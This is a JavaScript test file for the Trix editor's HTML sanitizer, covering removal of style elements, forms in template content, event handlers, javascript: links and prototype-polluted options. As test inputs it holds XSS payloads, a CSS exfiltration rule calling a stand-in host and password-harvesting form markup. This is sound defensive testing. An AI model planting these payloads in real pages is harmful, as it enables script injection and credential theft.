import {
  assert,
  attachmentHTML,
  test,
  testGroup,
} from "test/test_helper"

import DOMPurify from "dompurify"
import { HTMLSanitizer } from "../../trix/models"
import * as config from "../../trix/config"

testGroup("HTMLSanitizer", () => {
  test("strips custom tags", () => {
    const html = "<custom-tag></custom-tag>"
    const expectedHTML = ""
    const document = HTMLSanitizer.sanitize(html).body.innerHTML
    assert.equal(document, expectedHTML)
  })

  test("strips data-trix-serialized-attributes", () => {
    const html = "<div data-trix-serialized-attributes=\"{}\">content</div>"
    const sanitized = HTMLSanitizer.sanitize(html).body.innerHTML
    assert.notOk(sanitized.includes("data-trix-serialized-attributes"))
  })

  test("preserves other data-trix-* attributes", () => {
    const html = "<div data-trix-attachment=\"{}\">content</div>"
    const sanitized = HTMLSanitizer.sanitize(html).body.innerHTML
    assert.ok(sanitized.includes("data-trix-attachment"))
  })

  test("keeps custom tags configured for DOMPurify", () => {
    const config = {
      ADD_TAGS: [ "custom-tag" ],
      RETURN_DOM: true,
    }
    withDOMPurifyConfig(config, () => {
      const html = "<custom-tag></custom-tag>"
      const expectedHTML = "<custom-tag></custom-tag>"
      const document = HTMLSanitizer.sanitize(html).body.innerHTML
      assert.equal(document, expectedHTML)
    })
  })

  test("removes a style element whose text would parse as markup", () => {
    const html = "<svg><p><style><a title=\"</style><img src=x onerror=xss()>\"></style></p></svg>"
    const body = HTMLSanitizer.sanitize(html).getBody()

    assert.notOk(body.querySelector("style"), body.innerHTML)
    assert.notOk(body.querySelector("[onerror]"), body.innerHTML)
  })

  test("strips a style element like a script element", () => {
    const html = "<style>.x { color: red }</style><p>keep</p>"
    const body = HTMLSanitizer.sanitize(html).getBody()

    assert.notOk(body.querySelector("style"), body.innerHTML)
    assert.ok(body.querySelector("p"), body.innerHTML)
  })

  test("strips a style element rendered inside attachment content, including an attribute-selector CSS exfiltration payload", () => {
    const exfil = "input[value^=\"a\"] { background: url(https://trix-exfil.example/leak) }"
    const html = `<figure data-trix-attachment='{"contentType":"text/html","content":"rendered"}'><style>${exfil}</style><p>attachment body</p></figure>`
    const body = HTMLSanitizer.sanitize(html).getBody()

    assert.ok(body.querySelector("figure"), "attachment element was dropped")
    assert.notOk(body.querySelector("style"), body.innerHTML)
    assert.notOk(body.innerHTML.includes("trix-exfil.example"), body.innerHTML)
  })

  test("strips data-trix-serialized-attributes containing markup when sanitizing for XML", () => {
    const html = "<div data-trix-serialized-attributes='{\"a\":\"</style>\"}'>content</div>"
    const body = HTMLSanitizer.sanitize(html, { purifyOptions: { SAFE_FOR_XML: true } }).getBody()
    assert.notOk(body.innerHTML.includes("data-trix-serialized-attributes"))
  })

  test("keeps Trix attributes containing markup when sanitizing for XML", () => {
    const markupValues = [ "</style>", "</title>", "</textarea>", "<![endif]-->", "]>" ]

    markupValues.forEach((markup) => {
      const value = `{"contentType":"text/html","content":"${markup}"}`
      const html = `<figure data-trix-attachment='${value}'></figure>`
      const body = HTMLSanitizer.sanitize(html, { purifyOptions: { SAFE_FOR_XML: true } }).getBody()
      const kept = body.querySelector("figure").getAttribute("data-trix-attachment")
      assert.deepEqual(JSON.parse(kept), JSON.parse(value))
      assert.notOk(/[<>]/.test(kept), "raw angle brackets left in: " + kept)
    })
  })

  test("removes other attributes containing markup when sanitizing for XML", () => {
    const html = "<a href=\"#\" class=\"</style>\">a</a>"
    const body = HTMLSanitizer.sanitize(html, { purifyOptions: { SAFE_FOR_XML: true } }).getBody()
    assert.equal(body.querySelector("a").hasAttribute("class"), false)
  })

  // DOMPurify's SAFE_FOR_XML attribute rule drops any attribute whose value contains a
  // sequence that could close a raw-text element or a comment, before the forceKeepAttr set
  // by Trix's uponSanitizeAttribute hook is honored. sanitizeElement escapes the angle
  // brackets in the JSON attachment attributes first, so the value never trips the rule and
  // what comes out carries no raw angle brackets either.
  const safeForXMLTriggers = [
    "</style>", "</script>", "</title>", "</xmp>", "</textarea>", "</noscript>", "</iframe>", "</noembed>", "</noframes>",
    "-->", "--!>", "]]>",
  ]

  safeForXMLTriggers.forEach((trigger) => {
    test(`keeps attachment JSON containing ${trigger} under SAFE_FOR_XML`, () => {
      const attachment = { contentType: "text/html", content: `<p>before ${trigger} after</p>` }
      const attributes = { caption: `caption ${trigger}` }
      const sanitized = HTMLSanitizer.sanitize(attachmentHTML(attachment, attributes), { purifyOptions: { SAFE_FOR_XML: true } })
      const figure = sanitized.body.querySelector("figure")

      assert.ok(figure, "attachment element was dropped")
      assert.deepEqual(JSON.parse(figure.getAttribute("data-trix-attachment")), attachment)
      assert.deepEqual(JSON.parse(figure.getAttribute("data-trix-attributes")), attributes)
      assert.notOk(/[<>]/.test(figure.getAttribute("data-trix-attachment")), "raw angle brackets left in attachment JSON")
      assert.notOk(/[<>]/.test(figure.getAttribute("data-trix-attributes")), "raw angle brackets left in attributes JSON")
    })
  })

  test("removes a Trix attribute that isn't JSON when its value contains a trigger under SAFE_FOR_XML", () => {
    const html = "<figure data-trix-attachment='{\"contentType\":\"image/png\"}' data-trix-attributes='caption -->' data-trix-content-type='</style>'></figure>"
    const figure = HTMLSanitizer.sanitize(html, { purifyOptions: { SAFE_FOR_XML: true } }).body.querySelector("figure")

    assert.ok(figure, "attachment element was dropped")
    assert.equal(figure.getAttribute("data-trix-attachment"), "{\"contentType\":\"image/png\"}")
    assert.notOk(figure.hasAttribute("data-trix-attributes"), "non-JSON attribute was kept")
    assert.notOk(figure.hasAttribute("data-trix-content-type"), "non-JSON attribute was kept")
  })

  test("keeps nested attachment JSON containing </style> under SAFE_FOR_XML", () => {
    const inner = { contentType: "text/html", content: "<style>p { color: red }</style><p>quoted</p>" }
    const attachment = { contentType: "text/html", content: `<p>reply</p>${attachmentHTML(inner)}` }
    const sanitized = HTMLSanitizer.sanitize(attachmentHTML(attachment), { purifyOptions: { SAFE_FOR_XML: true } })
    const figure = sanitized.body.querySelector("figure")

    assert.ok(figure, "attachment element was dropped")
    assert.deepEqual(JSON.parse(figure.getAttribute("data-trix-attachment")), attachment)
  })

  test("keeps attachment attributes JSON containing </style> under SAFE_FOR_XML", () => {
    const attachment = { contentType: "image/png", filename: "example.png" }
    const attributes = { caption: "</style>" }
    const sanitized = HTMLSanitizer.sanitize(attachmentHTML(attachment, attributes), { purifyOptions: { SAFE_FOR_XML: true } })
    const figure = sanitized.body.querySelector("figure")

    assert.ok(figure, "attachment element was dropped")
    assert.deepEqual(JSON.parse(figure.getAttribute("data-trix-attachment")), attachment)
    assert.deepEqual(JSON.parse(figure.getAttribute("data-trix-attributes")), attributes)
  })

  test("removes content after the closing html tag", () => {
    const html = "<html><body><div>a</div></body></html>\u0000gunk"
    assert.equal(HTMLSanitizer.sanitize(html).getHTML(), "<div>a</div>")
  })

  test("keeps content after a closing html tag inside an attribute, a comment or raw text", () => {
    const html = "<div data-trix-attributes='{\"a\":\"</html>\"}'>a</div><!-- </html> --!><div title=\"</html>\">b</div><textarea></html></textarea><style>.x::after { content: \"</html>\" }</style><div>c</div></html>gunk"
    const sanitized = HTMLSanitizer.sanitize(html).getHTML()

    assert.ok(sanitized.startsWith("<div data-trix-attributes=\"{&quot;a&quot;:&quot;\\u003c/html\\u003e&quot;}\">a</div><div>b</div><textarea>&lt;/html&gt;</textarea>"), sanitized)
    assert.ok(sanitized.endsWith("<div>c</div>"), sanitized)
  })

  test("keeps content after two closing html tags inside one attribute value", () => {
    const attributes = { caption: "<html><body>one</body></html><html><body>two</body></html>" }
    const html = `${attachmentHTML({ contentType: "image/png" }, attributes)}<div title="</html> and </html>">a</div></html>gunk`
    const body = HTMLSanitizer.sanitize(html).getBody()

    assert.deepEqual(JSON.parse(body.querySelector("figure").getAttribute("data-trix-attributes")), attributes)
    assert.equal(body.querySelector("div").textContent, "a")
    assert.notOk(body.textContent.includes("gunk"), body.innerHTML)
  })

  test("ignores marker elements supplied by the input when finding the closing html tag", () => {
    const content = "<div title=\"</html>\">a</div><div>b</div>"
    const markers = `<trix-closing-html-tag data-offset=${content.indexOf("</html>")}></trix-closing-html-tag><trix-closing-html-tag></trix-closing-html-tag>`
    assert.equal(HTMLSanitizer.sanitize(content + markers).getHTML(), "<div>a</div><div>b</div>")
  })

  test("treats a closing html tag followed by non-ASCII whitespace as the browser does", () => {
    const html = "<div>a</div></html\u00a0><div>b</div>"
    assert.equal(HTMLSanitizer.sanitize(html).getHTML(), "<div>a</div><div>b</div>")
  })

  test("ignores options inherited from Object.prototype", () => {
    const inherited = {
      allowedAttributes: [ "title" ],
      forbiddenProtocols: [],
      forbiddenElements: [],
      purifyOptions: { ADD_TAGS: [ "custom-tag" ] },
    }

    withObjectPrototype(inherited, () => {
      const sanitizer = new HTMLSanitizer("<div title=\"leaked\"><a href=\"javascript:alert(1)\">link</a><form></form><custom-tag>x</custom-tag></div>")
      sanitizer.sanitizeElements()

      assert.notOk(sanitizer.body.querySelector("div").hasAttribute("title"), "inherited allowedAttributes was used")
      assert.notOk(sanitizer.body.querySelector("a").hasAttribute("href"), "inherited forbiddenProtocols was used")
      assert.notOk(sanitizer.body.querySelector("form"), "inherited forbiddenElements was used")
      assert.deepEqual(sanitizer.purifyOptions, {})

      const sanitized = HTMLSanitizer.sanitize("<custom-tag>x</custom-tag>").getHTML()
      assert.equal(sanitized, "x")
    })
  })

  test("ignores inherited options when an options object is passed", () => {
    withObjectPrototype({ allowedAttributes: [ "title" ], purifyOptions: { ADD_TAGS: [ "custom-tag" ] } }, () => {
      const sanitized = HTMLSanitizer.sanitize("<div title=\"leaked\" class=\"kept\"><custom-tag>x</custom-tag></div>", { allowedAttributes: [ "class" ] }).getHTML()
      assert.equal(sanitized, "<div class=\"kept\">x</div>")
    })
  })

  test("clears DOMPurify config after sanitizing", () => {
    try {
      HTMLSanitizer.sanitize("<a href=\"custom:value\">link</a>", { purifyOptions: { ALLOWED_URI_REGEXP: /^custom:/ } })
      assert.notOk(DOMPurify.isValidAttribute("a", "href", "custom:value"))
    } finally {
      DOMPurify.clearConfig()
    }
  })

  test("clears DOMPurify config when it can't be applied", () => {
    const purifyOptions = { ALLOWED_URI_REGEXP: /^custom:/, TRUSTED_TYPES_POLICY: {} }

    try {
      // DOMPurify keeps the rules it last parsed unless its config is cleared
      DOMPurify.isValidAttribute("a", "href", "custom:value")
      assert.throws(() => HTMLSanitizer.sanitize("<a href=\"custom:value\">link</a>", { purifyOptions }))
      assert.notOk(DOMPurify.isValidAttribute("a", "href", "custom:value"))
    } finally {
      DOMPurify.clearConfig()
    }
  })

  test("leaves malformed attachment JSON alone", () => {
    const html = "<figure data-trix-attachment=\"{&quot;x:}<\" data-trix-attributes=\"<>\"></figure>"
    const figure = HTMLSanitizer.sanitize(html).body.querySelector("figure")

    assert.equal(figure.getAttribute("data-trix-attachment"), "{\"x:}<")
    assert.equal(figure.getAttribute("data-trix-attributes"), "<>")
  })

  testGroup("template content", () => {
    const sanitizeInTemplate = (inner) =>
      HTMLSanitizer.sanitize(`<div><template>${inner}</template></div>`).body

    const countInTemplates = (body, selector) =>
      Array.from(body.querySelectorAll("template"))
        .reduce((count, template) => count + template.content.querySelectorAll(selector).length, 0)

    test("removes forbidden elements inside template content", () => {
      const body = sanitizeInTemplate("<form action=\"/steal\" method=\"post\"><input name=\"a\"></form>")
      assert.equal(countInTemplates(body, "form"), 0, "a <form> inside a <template> must be removed")
    })

    test("removes forbidden elements inside nested template content", () => {
      const body = sanitizeInTemplate("<template><form action=\"/steal\" method=\"post\"></form></template>")
      const innerTemplate = body.querySelector("template").content.querySelector("template")

      assert.ok(innerTemplate, "the inner <template> should survive")
      assert.equal(innerTemplate.content.querySelectorAll("form").length, 0, "a <form> inside a nested <template> must be removed")
    })

    test("strips disallowed attributes inside template content", () => {
      const body = sanitizeInTemplate("<div id=\"keep-me\" onclick=\"pwn()\">text</div>")
      const div = body.querySelector("template").content.querySelector("div")

      assert.ok(div, "the <div> itself should survive")
      assert.notOk(div.hasAttribute("id"), "id is not in allowedAttributes and must be stripped")
      assert.notOk(div.hasAttribute("onclick"), "onclick must be stripped")
    })

    // The report behind this group: a form in attachment content, rendered into a shadow
    // root, where the browser autofilled a saved password into it and the user's Enter
    // submitted it same-origin.
    test("removes a form inside template content along with its autofill fields", () => {
      const body = sanitizeInTemplate("<form action=\"/password\" method=\"post\">" +
        "<input type=\"password\" name=\"current_password\" autocomplete=\"current-password\">" +
        "<button>Send</button></form>")

      assert.equal(countInTemplates(body, "form"), 0)
      assert.equal(countInTemplates(body, "input, button"), 0)
    })

    test("keeps the attributes HTML email uses for layout inside template content", () => {
      const quoted = "<table border=\"1\" cellpadding=\"4\" cellspacing=\"0\" bgcolor=\"#eee\" align=\"center\" summary=\"Quoted\">" +
        "<colgroup><col span=\"2\"></colgroup><tbody><tr><th scope=\"col\">From</th>" +
        "<td colspan=\"2\" rowspan=\"1\" valign=\"top\" nowrap=\"\" dir=\"rtl\" lang=\"he\">" +
        "<font face=\"Arial\" color=\"#333\" size=\"2\">quoted</font></td></tr></tbody></table>" +
        "<br clear=\"all\"><hr noshade=\"\"><ol start=\"3\"><li>item</li></ol>" +
        "<img src=\"https://example.com/logo.png\" alt=\"Logo\" title=\"Logo\">"
      const body = sanitizeInTemplate(quoted)

      assert.equal(body.querySelector("template").innerHTML, quoted)
    })

    // DOMPurify keeps every one of these attributes, so only Trix's template allowlist
    // removes them. Rendered into the page rather than a shadow root, they would click or
    // command a host control, submit a host form, or shadow a host element's id.
    test("strips attributes that act on other elements inside template content", () => {
      const body = sanitizeInTemplate("<label for=\"send\" id=\"send-label\">Open</label>" +
        "<button commandfor=\"dialog\" command=\"close\" popovertarget=\"menu\" name=\"commit\">Open</button>" +
        "<input type=\"submit\" autocomplete=\"current-password\" data-controller=\"composer\">" +
        "<div popover=\"\" tabindex=\"0\">menu</div>")
      const elements = Array.from(body.querySelector("template").content.querySelectorAll("*"))

      assert.deepEqual(elements.map((element) => element.localName), [ "label", "button", "input", "div" ])
      assert.deepEqual(elements.flatMap((element) => element.getAttributeNames()), [])
    })

    test("still removes a forbidden element at the top level", () => {
      const body = HTMLSanitizer.sanitize("<form action=\"/steal\" method=\"post\"></form>").body
      assert.equal(body.querySelectorAll("form").length, 0)
    })

    test("still removes a script inside template content", () => {
      const body = sanitizeInTemplate("<script>window.pwned = true</script>")
      assert.equal(countInTemplates(body, "script"), 0)
    })

    test("leaves permitted content inside a template alone", () => {
      const body = sanitizeInTemplate("<table><tbody><tr><td>cell</td></tr></tbody></table><a href=\"https://example.com/\">link</a>")

      assert.equal(countInTemplates(body, "table"), 1, "a table must survive")
      assert.equal(countInTemplates(body, "a[href^=\"https:\"]"), 1, "an https link must survive")
    })
  })

})

const withDOMPurifyConfig = (attrConfig = {}, fn) => {
  withConfig("dompurify", attrConfig, fn)
}

const withObjectPrototype = (properties = {}, fn) => {
  const keys = Object.keys(properties)
  try {
    keys.forEach((key) => {
      Object.prototype[key] = properties[key]
    })
    fn()
  } finally {
    keys.forEach((key) => {
      delete Object.prototype[key]
    })
  }
}

const withConfig = (section, newConfig = {}, fn) => {
  const originalConfig = Object.assign({}, config[section])
  const copy = (section, properties) => {
    for (const [ key, value ] of Object.entries(properties)) {
      if (value) {
        config[section][key] = value
      } else {
        delete config[section][key]
      }
    }
  }

  try {
    copy(section, newConfig)
    fn()
  } finally {
    Object.keys(config[section]).forEach((key) => delete config[section][key])
    Object.assign(config[section], originalConfig)
  }
}
